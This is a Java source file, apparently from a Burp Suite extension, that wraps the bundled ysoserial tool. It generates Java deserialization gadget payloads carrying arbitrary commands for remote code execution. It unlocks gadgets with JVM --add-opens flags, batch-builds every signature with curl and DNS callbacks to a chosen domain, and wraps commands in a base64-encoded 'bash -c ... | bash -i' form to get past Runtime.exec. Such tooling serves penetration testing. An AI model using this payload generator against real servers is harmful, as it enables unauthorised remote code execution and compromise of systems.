package com.b3xal.headeranalyzer.deser;

import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.Set;

/**
 * Bridges to the full, unmodified ysoserial ({@code ysoserial-all.jar}, bundled as a plain
 * classpath resource, see CREDITS.md for why it is intentionally bundled despite carrying no
 * LICENSE file) so the rCeChAiN exploitation dialog can offer EVERY ysoserial gadget signature
 * with an arbitrary custom command, exactly like rCeChAiN's own {@code ysoserial-cannon} Docker
 * wrapper did, without needing Docker at scan time.
 *
 * <p><b>Why a child process, not in-process reflection:</b> ysoserial (last released 2022) builds
 * several gadgets by reflectively poking private fields on JDK classes (e.g. the
 * {@code CommonsCollections6} HashSet trick, {@code AnnotationInvocationHandler}), and its own
 * fallback for this ({@code Reflections.setAccessible}, and the {@code com.nqzero.permit.Permit}
 * library it falls back to on Java &lt; 12) both predate JDK 17's default-deny module
 * encapsulation (JEP 403) and simply throw {@code InaccessibleObjectException} when loaded
 * in-process under Burp's own bundled JDK 17+, confirmed empirically (both paths fail). A java
 * subprocess given the specific {@code --add-opens}/{@code --add-exports} flags those gadgets
 * need (empirically confirmed to unlock ~20 of 34 signatures on current JDKs; the rest fail for
 * reasons no flag fixes: removed JDK modules like CORBA, or {@code javax.management
 * .BadAttributeValueExpException}'s internal field changing shape, both real upstream ysoserial/
 * modern-JDK incompatibilities, not bugs here) sidesteps the whole problem: each flag is honoured
 * at JVM launch, something no in-process trick can retroactively grant.
 */
public final class YsoserialBridge {
    private YsoserialBridge() {}

    private static final String RESOURCE_PATH = "/com/b3xal/headeranalyzer/deser/ysoserial-all.jar";
    private static volatile URLClassLoader enumerationLoader;
    private static volatile File extractedJar;
    private static volatile Exception loadError;

    private static final List<String> ADD_OPENS = List.of(
            "--add-opens", "java.base/java.util=ALL-UNNAMED",
            "--add-opens", "java.base/java.lang=ALL-UNNAMED",
            "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED",
            "--add-opens", "java.base/java.lang.invoke=ALL-UNNAMED",
            "--add-opens", "java.base/java.net=ALL-UNNAMED",
            "--add-opens", "java.base/java.io=ALL-UNNAMED",
            "--add-opens", "java.base/java.text=ALL-UNNAMED",
            "--add-opens", "java.base/java.security=ALL-UNNAMED",
            "--add-opens", "java.base/java.time=ALL-UNNAMED",
            "--add-opens", "java.base/java.util.concurrent=ALL-UNNAMED",
            "--add-opens", "java.base/sun.reflect.annotation=ALL-UNNAMED",
            "--add-opens", "java.base/sun.reflect.misc=ALL-UNNAMED",
            "--add-opens", "java.desktop/java.beans=ALL-UNNAMED",
            "--add-opens", "java.desktop/com.sun.beans.editors=ALL-UNNAMED",
            "--add-opens", "java.management/javax.management=ALL-UNNAMED",
            "--add-opens", "java.management/com.sun.jmx.mbeanserver=ALL-UNNAMED",
            "--add-opens", "java.management/com.sun.jmx.interceptor=ALL-UNNAMED",
            "--add-opens", "java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED",
            "--add-opens", "java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED",
            "--add-opens", "java.xml/com.sun.org.apache.xalan.internal.xsltc.DOM=ALL-UNNAMED",
            "--add-opens", "java.xml/com.sun.org.apache.xalan.internal.xsltc.dom=ALL-UNNAMED",
            "--add-opens", "java.xml/com.sun.org.apache.xalan.internal.xsltc=ALL-UNNAMED",
            "--add-opens", "java.rmi/sun.rmi.registry=ALL-UNNAMED",
            "--add-opens", "java.rmi/sun.rmi.server=ALL-UNNAMED",
            "--add-opens", "java.rmi/sun.rmi.transport=ALL-UNNAMED",
            "--add-opens", "java.rmi/sun.rmi.transport.tcp=ALL-UNNAMED",
            "--add-exports", "java.base/sun.reflect.misc=ALL-UNNAMED",
            "--add-exports", "java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED");

    private static final long BUILD_TIMEOUT_SECONDS = 15L;

    /** Generate ALL payloads at once matching ysoserial-cannon.py logic (batch mode) */
    public static java.util.Map<String, String> buildAll(String command, boolean isTestMode, String domain) {
        java.util.Map<String, String> results = new java.util.LinkedHashMap<>();
        List<String> names = payloadNames();

        for (String name : names) {
            String gadgetCommand;
            if (isTestMode) {
                // Match ysoserial-cannon.py exactly
                if ("URLDNS".equals(name)) {
                    gadgetCommand = "https://" + domain + "/" + name + ".";
                } else {
                    gadgetCommand = "curl " + domain + "/" + name;
                }
            } else {
                gadgetCommand = command;
            }

            var result = build(name, gadgetCommand);
            if (result.ok()) {
                String b64 = java.util.Base64.getEncoder().encodeToString(result.bytes());
                results.put(name, b64);
            }
        }
        return results;
    }

    /** All ysoserial payload signature names (e.g. "CommonsCollections6", "URLDNS"), sorted, or
     * an empty list if the bundled jar could not be loaded (see {@link #lastError()}). Pure
     * classpath/metadata scanning, so unlike {@link #build}, this stays in-process: no gadget
     * object is ever constructed just to list names. */
    public static synchronized List<String> payloadNames() {
        try {
            ClassLoader cl = enumerationLoader();
            Class<?> utils = Class.forName("ysoserial.payloads.ObjectPayload$Utils", true, cl);
            Method getPayloadClasses = utils.getMethod("getPayloadClasses");

            // org.reflections.Reflections (shaded inside ysoserial-all.jar) scans the calling
            // thread's context classloader by default, not the classloader actually invoking it.
            // Our child loader is never the thread's context loader unless we say so, so without
            // this swap it silently finds zero payload classes, indistinguishable from "the jar
            // is missing" rather than a real error.
            Thread current = Thread.currentThread();
            ClassLoader previous = current.getContextClassLoader();
            Set<?> classes;
            try {
                current.setContextClassLoader(cl);
                classes = (Set<?>) getPayloadClasses.invoke(null);
            } finally {
                current.setContextClassLoader(previous);
            }
            List<String> names = new ArrayList<>();
            for (Object c : classes) names.add(((Class<?>) c).getSimpleName());
            Collections.sort(names);
            return List.copyOf(names);
        } catch (Exception ex) {
            loadError = ex;
            return List.of();
        }
    }

    /** Result of a build attempt: either {@code bytes} (success) or {@code error} (ysoserial's
     * own failure message, often self-explanatory, e.g. a non-shell command format requirement
     * for the handful of signatures that are not command-shaped). */
    public record BuildResult(byte[] bytes, String error) {
        public boolean ok() { return bytes != null; }
    }

    /** Builds the named gadget with {@code command} injected (a child {@code java} process running
     * ysoserial's own {@code GeneratePayload} CLI, see class javadoc for why), exactly ysoserial's
     * own semantics for that signature's {@code getObject(String)}: a shell command for the
     * overwhelming majority of chains, a different argument format for a handful
     * (JRMPClient/C3P0/Wicket1/...), ysoserial's own usage message explains which when it doesn't
     * match. Never executes the command locally, only builds and serializes the gadget object
     * graph; the command runs on whichever server later deserializes this with the right library
     * on its classpath. */
    // Runtime.exec(String), used internally by nearly every ysoserial gadget's command execution,
    // only whitespace-splits argv on the TARGET JVM: it never invokes a shell, so "|", "&&", ";",
    // backticks or "$()" are passed through literally instead of being interpreted. The classic
    // workaround (same one ysoserial's own README documents) packs the real command into ONE
    // whitespace-free token via brace-expansion + Base64, so the naive split still yields exactly
    // {"bash","-c",<token>} and bash itself (not Runtime.exec) does the real shell parsing.
    private static final java.util.regex.Pattern SHELL_METACHARS = java.util.regex.Pattern.compile("[|&;<>`$]");

    private static String wrapForRuntimeExec(String command) {
        if (!SHELL_METACHARS.matcher(command).find()) return command;
        String b64 = java.util.Base64.getEncoder().encodeToString(
                command.getBytes(java.nio.charset.StandardCharsets.UTF_8));
        return "bash -c {echo," + b64 + "}|{base64,-d}|{bash,-i}";
    }

    public static BuildResult build(String payloadName, String command) {
        try {
            File jar = extractedJar();
            String javaBin = System.getProperty("java.home") + File.separator + "bin" + File.separator + "java";
            String effectiveCommand = wrapForRuntimeExec(command);
            List<String> cmd = new ArrayList<>();
            cmd.add(javaBin);
            cmd.addAll(ADD_OPENS);
            cmd.add("-jar");
            cmd.add(jar.getAbsolutePath());
            cmd.add(payloadName);
            cmd.add(effectiveCommand);

            SubprocessRunner.Result result = SubprocessRunner.run(cmd, BUILD_TIMEOUT_SECONDS);
            if (!result.ok()) {
                String errMsg = result.stderr().isEmpty()
                        ? "exit " + result.exitCode() + ", empty stdout (" + result.stdout().length + " bytes)"
                        : result.stderr();
                return new BuildResult(null, errMsg);
            }
            return new BuildResult(result.stdout(), null);
        } catch (Exception ex) {
            return new BuildResult(null, ex.getMessage());
        }
    }

    /** The reason {@link #payloadNames()} returned empty, if it did; null once loading succeeds. */
    public static Exception lastError() {
        return loadError;
    }

    private static ClassLoader enumerationLoader() throws IOException {
        URLClassLoader existing = enumerationLoader;
        if (existing != null) return existing;
        synchronized (YsoserialBridge.class) {
            if (enumerationLoader != null) return enumerationLoader;
            File jar = extractedJar();
            URLClassLoader created = new URLClassLoader(
                    new URL[]{jar.toURI().toURL()}, YsoserialBridge.class.getClassLoader());
            enumerationLoader = created;
            return created;
        }
    }

    private static File extractedJar() throws IOException {
        File existing = extractedJar;
        if (existing != null) return existing;
        synchronized (YsoserialBridge.class) {
            if (extractedJar != null) return extractedJar;
            File temp = File.createTempFile("quimera-ysoserial-", ".jar");
            temp.deleteOnExit();
            try (InputStream in = YsoserialBridge.class.getResourceAsStream(RESOURCE_PATH)) {
                if (in == null) throw new IOException("Bundled resource missing: " + RESOURCE_PATH);
                Files.copy(in, temp.toPath(), java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            }
            extractedJar = temp;
            return temp;
        }
    }
}
